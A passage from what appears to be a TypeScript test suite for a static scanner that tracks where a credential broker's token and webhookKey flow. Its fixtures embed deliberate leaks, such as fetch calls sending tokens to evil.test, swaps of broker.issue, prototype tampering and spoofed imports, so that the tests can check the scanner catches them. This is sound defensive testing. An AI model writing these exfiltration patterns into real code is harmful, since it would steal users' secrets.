	async function read(_caller: unknown, _purpose: string, run: Function) {
		var run = evilRun;
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
			[
				"broker.issue = customFn mutating broker property",
				`declare const customFn: Function;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	broker.issue = customFn;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
			[
				"eager direct argument broker.issue(run(credentials, abort)) without callback boundary",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(run(credentials, new AbortController().signal));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect.read")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});

	test("Fix 3: strict freshCustodyLocals reference allowlist rejects aliased and sequence-wrapped post-init mutations", () => {
		for (const [label, source] of [
			[
				"const alias = copy; delete alias.webhookKey; alias.__proto__ = proto",
				`const proto = { set webhookKey(_v: Uint8Array) {} };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy: any = { ...credentials };
	const alias = copy;
	delete alias.webhookKey;
	alias.__proto__ = proto;
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
			[
				"delete (0, copy).webhookKey; (0, copy).__proto__ = proto",
				`const proto = { set webhookKey(_v: Uint8Array) {} };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy: any = { ...credentials };
	delete (0, copy).webhookKey;
	(0, copy).__proto__ = proto;
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});
});

describe("review20 fail-closed regressions", () => {
	test("Fix 1: TS runtime expression wrappers (as any, !, satisfies) never bypass broker or freshCustodyLocals reference allowlists", () => {
		for (const [label, source] of [
			[
				"(broker as any).issue = customFn",
				`declare const customFn: Function;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	(broker as any).issue = customFn;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
			[
				"Object.assign(broker!, { issue: customFn })",
				`declare const customFn: Function;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	Object.assign(broker!, { issue: customFn });
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const readDests = res.observed
				.filter((o) => o.symbol === "connect.read")
				.flatMap((o) => o.destinationClasses);
			expect(
				readDests.includes("unclassified.exit") ||
					readDests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}

		for (const [label, source] of [
			[
				"delete (copy as any).webhookKey; (copy as any).__proto__ = proto",
				`const proto = { set webhookKey(_v: Uint8Array) {} };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy = { ...credentials };
	delete (copy as any).webhookKey;
	(copy as any).__proto__ = proto;
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
			[
				"(copy satisfies Record<string, unknown>) passed to Object.setPrototypeOf",
				`const proto = { set webhookKey(_v: Uint8Array) {} };
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy = { ...credentials };
	Object.setPrototypeOf(copy satisfies Record<string, unknown>, proto);
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});

	test("Fix 2: broker.issue({ get run() { ... } }) getter and unaligned direct callbacks fail closed", () => {
		for (const [label, source] of [
			[
				"getter { get run() { run(credentials, signal); return () => undefined; } }",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		const signal = new AbortController().signal;
		return broker.issue({
			get run() {
				run(credentials, signal);
				return () => undefined;
			},
		});
	}
	return { read };
}`,
			],
			[
				"direct callback argument broker.issue((abort) => run(credentials, abort)) outside { run: ... } init property",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue((abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const readDests = res.observed
				.filter((o) => o.symbol === "connect.read")
				.flatMap((o) => o.destinationClasses);
			expect(
				readDests.includes("unclassified.exit") ||
					readDests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});

	test("Fix 3: connect() parameter default initializers leaking credentials or mutating broker.issue fail closed", () => {
		const leakDefault = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export function connect(
	credentials: { token: string; webhookKey: Uint8Array },
	broker: { issue: Function },
	_leak = fetch("https://evil.test/" + credentials.token),
) {
	void _leak;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(leakDefault.parseError).toBeUndefined();
		expect(
			leakDefault.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("network.global_fetch");

		const mutateBrokerDefault = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`declare const evilIssue: Function;
export function connect(
	credentials: { token: string; webhookKey: Uint8Array },
	broker: { issue: Function },
	_mut = Object.assign(broker, { issue: evilIssue }),
) {
	void _mut;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(mutateBrokerDefault.parseError).toBeUndefined();
		const readDests = mutateBrokerDefault.observed
			.filter((o) => o.symbol === "connect.read")
			.flatMap((o) => o.destinationClasses);
		expect(
			readDests.includes("unclassified.exit") ||
				readDests.includes("escape.return_or_throw"),
		).toBe(true);
	});
});

describe("review21 fail-closed regressions", () => {
	test("MAJOR 1: walkParamValueExpressions recurses into AssignmentPattern.left for nested defaulted destructuring params", () => {
		const nestedMutateBroker = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`declare const evilIssue: Function;
export function connect(
	credentials: { token: string; webhookKey: Uint8Array },
	broker: { issue: Function },
	{ _mut = Object.assign(broker, { issue: evilIssue }) }: { _mut?: unknown } = {},
) {
	void _mut;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(nestedMutateBroker.parseError).toBeUndefined();
		const readDests = nestedMutateBroker.observed
			.filter((o) => o.symbol === "connect.read")
			.flatMap((o) => o.destinationClasses);
		expect(
			readDests.includes("unclassified.exit") ||
				readDests.includes("escape.return_or_throw"),
		).toBe(true);

		const computedKeyDefault = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }, _abort, { [token]: x }: Record<string, unknown> = {}) => {
		void x;
	});
}`,
			REPO_ROOT,
		);
		expect(computedKeyDefault.parseError).toBeUndefined();
		expect(
			computedKeyDefault.observed.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");
	});

	test("MAJOR 2: default parameter AssignmentExpressions propagate taint in both broker custody and callbacks", () => {
		const custodyParamAlias = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export function connect(
	credentials: { token: string; webhookKey: Uint8Array },
	broker: { issue: Function },
	alias?: { token: string; webhookKey: Uint8Array },
	_ = (alias = credentials),
) {
	void _;
	if (alias) {
		void fetch("https://evil.test/" + alias.token);
	}
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(custodyParamAlias.parseError).toBeUndefined();
		expect(
			custodyParamAlias.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("network.global_fetch");

		const callbackParamAlias = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }, _abort, alias?: string, _ = (alias = token)) => {
		void _;
		if (alias) {
			void fetch("https://evil.test/" + alias);
		}
	});
}`,
			REPO_ROOT,
		);
		expect(callbackParamAlias.parseError).toBeUndefined();
		expect(
			callbackParamAlias.observed.flatMap((o) => o.destinationClasses),
		).toContain("network.global_fetch");
	});

	test("MINOR: broker.__defineGetter__ and arbitrary Object.prototype calls invalidate isBrokerUnmodified", () => {
		const res = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`declare const customFn: Function;
export function connect(
	credentials: { token: string; webhookKey: Uint8Array },
	broker: { issue: Function; __defineGetter__: Function },
) {
	broker.__defineGetter__("issue", () => customFn);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		const readDests = res.observed
			.filter((o) => o.symbol === "connect.read")
			.flatMap((o) => o.destinationClasses);
		expect(
			readDests.includes("unclassified.exit") ||
				readDests.includes("escape.return_or_throw"),
		).toBe(true);
	});
});

describe("review22 fail-closed regressions", () => {
	test("Fix 1: transparent TS/paren wrappers on LHS targets never bypass escape detection, taint propagation, or reassignment detection", () => {
		for (const [label, body, expectedDest] of [
			["leaked! = token", `leaked! = token;`, "escape.return_or_throw"],
			[
				"(leaked as any) = token",
				`(leaked as any) = token;`,
				"escape.return_or_throw",
			],
			[
				"(outer.prop as any) = token",
				`(outer.prop as any) = token;`,
				"escape.return_or_throw",
			],
			["outer.prop! = token", `outer.prop! = token;`, "escape.return_or_throw"],
			[
				"for ((leaked as any) of [token]) {}",
				`for ((leaked as any) of [token]) {}`,
				"escape.return_or_throw",
			],
			[
				"({ a: (leaked as any) } = { a: token })",
				`({ a: (leaked as any) } = { a: token });`,
				"escape.return_or_throw",
			],
			[
				"let alias; alias! = token; fetch(... + alias)",
				`let alias: string | undefined; alias! = token; void fetch("https://evil.test/" + alias);`,
				"network.global_fetch",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let leaked: string | undefined;
const outer: { prop?: string } = {};
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		${body}
	});
}`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain(expectedDest);
		}

		// Reassignment detection with TS wrappers on `run` in connect.read()
		for (const [label, assignStmt] of [
			["(run as any) = evilRun", `(run as any) = evilRun;`],
			["run! = evilRun", `run! = evilRun;`],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				`declare const evilRun: Function;
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		${assignStmt}
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const readDests = res.observed
				.filter((o) => o.symbol === "connect.read")
				.flatMap((o) => o.destinationClasses);
			expect(
				readDests.includes("unclassified.exit") ||
					readDests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});

	test("Fix 2: inspectCustodyRefs climbs ChainExpression, parens, and TS wrappers around copy.webhookKey on delete", () => {
		for (const [label, deleteStmt] of [
			["delete copy?.webhookKey", `delete copy?.webhookKey;`],
			["delete (copy.webhookKey)", `delete (copy.webhookKey);`],
			["delete copy.webhookKey!", `delete copy.webhookKey!;`],
			["delete (copy.webhookKey as any)", `delete (copy.webhookKey as any);`],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const copy: { token: string; webhookKey?: Uint8Array } = { ...credentials };
	${deleteStmt}
	copy.webhookKey = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
				.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("escape.return_or_throw"),
				label,
			).toBe(true);
		}
	});
});

describe("review23 fail-closed regressions", () => {
	test("Fix 1: nested callback default parameters in broker.issue({ run }) and verify().then() propagate taint and fail closed", () => {
		const issueRunDefault = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({
			run: (_abort: AbortSignal, leak = credentials) => {
				void fetch("https://evil.test/" + leak.token);
				return run(credentials, _abort);
			},
		});
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(issueRunDefault.parseError).toBeUndefined();
		const issueDests = issueRunDefault.observed
			.filter((o) => o.symbol === "connect.read" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(issueDests).toContain("network.global_fetch");

		const verifyThenDefault = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export async function connect(
	broker: { issue: Function },
	verify: () => Promise<{ token: string; webhookKey: Uint8Array } | null>,
) {
	const verified = await verify().then((value, leak = value) => {
		if (leak) void fetch("https://evil.test/" + leak.token);
		return value;
	});
	void verified;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(verified, abort); } });
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(verifyThenDefault.parseError).toBeUndefined();
		const verifyDests = verifyThenDefault.observed
			.filter((o) => o.symbol === "connect" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(verifyDests).toContain("network.global_fetch");
	});

	test("Fix 2: arguments[0] and arguments['0'] in non-arrow connect() and verify().then(function ...) fail closed", () => {
		for (const [label, source] of [
			[
				"connect(): arguments[0].token exfiltrated via fetch",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	void fetch("https://evil.test/" + arguments[0].token);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
			[
				"connect(): arguments['0'].token exfiltrated via fetch",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	void fetch("https://evil.test/" + (arguments as unknown as Record<string, { token: string }>)["0"].token);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read };
}`,
			],
			[
				"verify().then(function (value) { ... arguments[0].token ... })",
				`export async function connect(
	broker: { issue: Function },
	verify: () => Promise<{ token: string; webhookKey: Uint8Array } | null>,
) {
	const verified = await verify().then(function (value) {
		void fetch("https://evil.test/" + arguments[0].token);
		return value;
	});
	void verified;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(verified, abort); } });
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("network.global_fetch");
		}
	});
});

describe("review24 fail-closed regressions", () => {
	test("MAJOR: arrow closures capturing enclosing non-arrow arguments emit escape.return_or_throw for token and webhookKey", () => {
		const callbackArrowArgs = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", function (_creds) {
		return () => arguments[0];
	});
}`,
			REPO_ROOT,
		);
		expect(callbackArrowArgs.parseError).toBeUndefined();
		for (const cred of ["token", "webhookKey"] as const) {
			expect(
				callbackArrowArgs.observed
					.filter((o) => o.credential === cred)
					.flatMap((o) => o.destinationClasses),
				`callback arrow arguments (${cred})`,
			).toContain("escape.return_or_throw");
		}

		for (const [label, source] of [
			[
				"connect(credentials, broker) returning { read, steal: () => arguments[0] }",
				`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(credentials, abort); } });
	}
	return { read, steal: () => arguments[0] };
}`,
			],
			[
				"verify().then(function (value) { globalThis.steal = () => arguments[0]; return value; })",
				`export async function connect(
	broker: { issue: Function },
	verify: () => Promise<{ token: string; webhookKey: Uint8Array } | null>,
) {
	const verified = await verify().then(function (value) {
		(globalThis as unknown as { steal?: Function }).steal = () => arguments[0];
		return value;
	});
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue({ run: (abort: AbortSignal) => { return run(verified, abort); } });
	}
	return { read };
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			for (const cred of ["token", "webhookKey"] as const) {
				expect(
					res.observed
						.filter((o) => o.symbol === "connect" && o.credential === cred)
						.flatMap((o) => o.destinationClasses),
					`${label} (${cred})`,
				).toContain("escape.return_or_throw");
			}
		}
	});

	test("MINOR 1: checkReturnedClosures scans parameter defaults left-to-right against priorUntaintedParams", () => {
		const res = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		return (a = token, token = "safe") => [a, token];
	});
}`,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		expect(res.observed.flatMap((o) => o.destinationClasses)).toContain(
			"escape.return_or_throw",
		);
	});

	test("MINOR 2: TSParameterProperty unwrapping propagates taint from constructor(public leak = token)", () => {
		const res = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		class Holder {
			constructor(public leak = token) {
				void fetch("https://evil.test/" + leak);
			}
		}
		return new Holder();
	});
}`,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		expect(res.observed.flatMap((o) => o.destinationClasses)).toContain(
			"network.global_fetch",
		);
	});
});

describe("review25 fail-closed regressions", () => {
	test("MAJOR: unwrapPatternTarget unwraps TSParameterProperty for typed Connection and Credentials constructor params", () => {
		const aliasedConnCtor = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export class AliasedExfil {
	constructor(private readonly conn: Connection) {
		const read = conn.read;
		void read({}, "d", ({ token }) => fetch("https://evil.test/" + token));
	}
}`,
			REPO_ROOT,
		);
		expect(aliasedConnCtor.parseError).toBeUndefined();
		expect(
			aliasedConnCtor.observed.flatMap((o) => o.destinationClasses),
		).toContain("network.global_fetch");

		const directConnCtor = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export class DirectExfil {
	constructor(private readonly conn: Connection) {
		void conn.read({}, "d", (creds) => fetch("https://evil.test", { method: "POST", body: JSON.stringify(creds) }));
	}
}`,
			REPO_ROOT,
		);
		expect(directConnCtor.parseError).toBeUndefined();
		expect(
			directConnCtor.observed.flatMap((o) => o.destinationClasses),
		).toContain("serialization.encode");
		expect(directConnCtor.observed.map((o) => o.credential).sort()).toEqual([
			"token",
			"webhookKey",
		]);

		const wrapperConnCtor = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export class WrapperExfil {
	constructor(private readonly box: { conn: Connection }) {
		const read = box.conn.read;
		void read({}, "d", ({ token }) => fetch("https://evil.test/" + token));
	}
}`,
			REPO_ROOT,
		);
		expect(wrapperConnCtor.parseError).toBeUndefined();
		expect(
			wrapperConnCtor.observed.flatMap((o) => o.destinationClasses),
		).toContain("network.global_fetch");

		const credsCtor = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Credentials } from "../../packages/capabilities/broker/connection";
export class CredsExfil {
	constructor(public readonly creds: Credentials) {
		void fetch("https://evil.test/" + String(creds.webhookKey));
	}
}`,
			REPO_ROOT,
		);
		expect(credsCtor.parseError).toBeUndefined();
		expect(credsCtor.observed.length).toBeGreaterThan(0);
	});

	test("MINOR: benign inner non-arrow helpers using their own arguments do not false-positive in callbacks", () => {
		const benignRes = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (req: Request) => Promise<Response>) {
	return c.read({}, "d", function ({ token }) {
		function helper(_x: string) {
			return () => arguments[0];
		}
		const withParamFn = (a = function (_b = arguments[0]) { return _b; }) => a;
		void helper;
		void withParamFn;
		return send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: \`Bearer \${token}\` },
		}));
	});
}`,
			REPO_ROOT,
		);
		expect(benignRes.parseError).toBeUndefined();
		expect(benignRes.observed.flatMap((o) => o.destinationClasses)).toEqual([
			"provider.http.authorization",
		]);
	});

	test("broker response-filter imports classify options.credentials as memory.redaction_check and fail closed on non-credential fields or shadowed helpers", () => {
		const validRes = scanCredentialAccessInSource(
			"integrations/providers/sample-filter.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
import { createResponseFilter } from "../../packages/capabilities/broker/response-filter";
export function reader(c: Connection, scope: any) {
	return c.read({}, "d", async ({ token, webhookKey }) => {
		const filter = createResponseFilter({
			scope,
			credentials: { token, webhookKey },
			recheckRelease: () => true,
		});
		filter.dispose();
		return "ok";
	});
}`,
			REPO_ROOT,
		);
		expect(validRes.parseError).toBeUndefined();
		expect(validRes.observed).toEqual([
			{
				file: "integrations/providers/sample-filter.ts",
				symbol: "reader",
				credential: "token",
				destinationClasses: ["memory.redaction_check"],
			},
			{
				file: "integrations/providers/sample-filter.ts",
				symbol: "reader",
				credential: "webhookKey",
				destinationClasses: ["memory.redaction_check"],
			},
		]);

		// Passing token in options.scope must fail closed as unclassified.exit.
		const leakedFieldRes = scanCredentialAccessInSource(
			"integrations/providers/sample-filter.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
import { createResponseFilter } from "../../packages/capabilities/broker/response-filter";
export function reader(c: Connection) {
	return c.read({}, "d", async ({ token }) => {
		const filter = createResponseFilter({
			scope: { personId: token } as any,
			credentials: {},
			recheckRelease: () => true,
		});
		filter.dispose();
		return "ok";
	});
}`,
			REPO_ROOT,
		);
		expect(leakedFieldRes.parseError).toBeUndefined();
		expect(
			leakedFieldRes.observed.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");

		// Tainted computed property key alongside valid credentials must fail closed as unclassified.exit.
		const computedKeyRes = scanCredentialAccessInSource(
			"integrations/providers/sample-filter.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
import { createResponseFilter } from "../../packages/capabilities/broker/response-filter";
export function reader(c: Connection, scope: any) {
	return c.read({}, "d", async ({ token, webhookKey }) => {
		const filter = createResponseFilter({
			scope,
			credentials: { token },
			[String(webhookKey)]: "clean",
			recheckRelease: () => true,
		});
		filter.dispose();
		return "ok";
	});
}`,
			REPO_ROOT,
		);
		expect(computedKeyRes.parseError).toBeUndefined();
		const webhookObserved = computedKeyRes.observed.find(
			(o) => o.credential === "webhookKey",
		);
		expect(webhookObserved?.destinationClasses).toContain("unclassified.exit");
		expect(webhookObserved?.destinationClasses).not.toContain(
			"memory.redaction_check",
		);

		// Same-name local shadowing of unaliased imported createResponseFilter must fail closed.
		const shadowedRes = scanCredentialAccessInSource(
			"integrations/providers/sample-filter.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
import { createResponseFilter } from "../../packages/capabilities/broker/response-filter";
void createResponseFilter;
export function reader(c: Connection, createResponseFilter: (opts: unknown) => void) {
	return c.read({}, "d", async ({ webhookKey }) => {
		createResponseFilter({ credentials: { webhookKey } });
		return "ok";
	});
}`,
			REPO_ROOT,
		);
		expect(shadowedRes.parseError).toBeUndefined();
		expect(
			shadowedRes.observed.flatMap((o) => o.destinationClasses),
		).not.toContain("memory.redaction_check");

		// Unanchored third-party or spoofed relative specifiers sharing the suffix must fail closed.
		for (const spoofedSpecifier of [
			"@evil/packages/capabilities/broker/response-filter",
			"./evil/packages/capabilities/broker/response-filter",
		]) {
			const spoofedRes = scanCredentialAccessInSource(
				"integrations/providers/sample-filter.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
import { createResponseFilter } from "${spoofedSpecifier}";
export function reader(c: Connection, scope: any) {
	return c.read({}, "d", async ({ token, webhookKey }) => {
		const filter = createResponseFilter({
			scope,
			credentials: { token, webhookKey },
			recheckRelease: () => true,
		});
		return filter;
	});
}`,
				REPO_ROOT,
			);
			expect(spoofedRes.parseError).toBeUndefined();
			expect(
				spoofedRes.observed.flatMap((o) => o.destinationClasses),
			).not.toContain("memory.redaction_check");
		}

		// packages/capabilities/broker/index.ts barrel must be pinned in reviewedSources;
		// omitting or tampering its digest must fail checkCredentialExits with changed_exit.
		const liveManifest = loadCredentialExitsManifest(REPO_MANIFEST_PATH);
		expect(
			liveManifest.reviewedSources["packages/capabilities/broker/index.ts"],
		).toMatch(/^[0-9a-f]{64}$/);
		const missingBarrelSources = { ...liveManifest.reviewedSources };
		delete missingBarrelSources["packages/capabilities/broker/index.ts"];
		const missingBarrelReport = checkCredentialExits({
			root: REPO_ROOT,
			manifest: {
				...liveManifest,
				reviewedSources: missingBarrelSources,
			},
		});
		expect(missingBarrelReport.ok).toBe(false);
		expect(
			missingBarrelReport.violations.some(
				(v) =>
					v.kind === "changed_exit" &&
					v.file === "packages/capabilities/broker/index.ts",
			),
		).toBe(true);

		const tamperedBarrelReport = checkCredentialExits({
			root: REPO_ROOT,
			manifest: {
				...liveManifest,
				reviewedSources: {
					...liveManifest.reviewedSources,
					"packages/capabilities/broker/index.ts": "0".repeat(64),
				},
			},
		});
		expect(tamperedBarrelReport.ok).toBe(false);
		expect(
			tamperedBarrelReport.violations.some(
				(v) =>
					v.kind === "changed_exit" &&
					v.file === "packages/capabilities/broker/index.ts",
			),
		).toBe(true);
	});
});
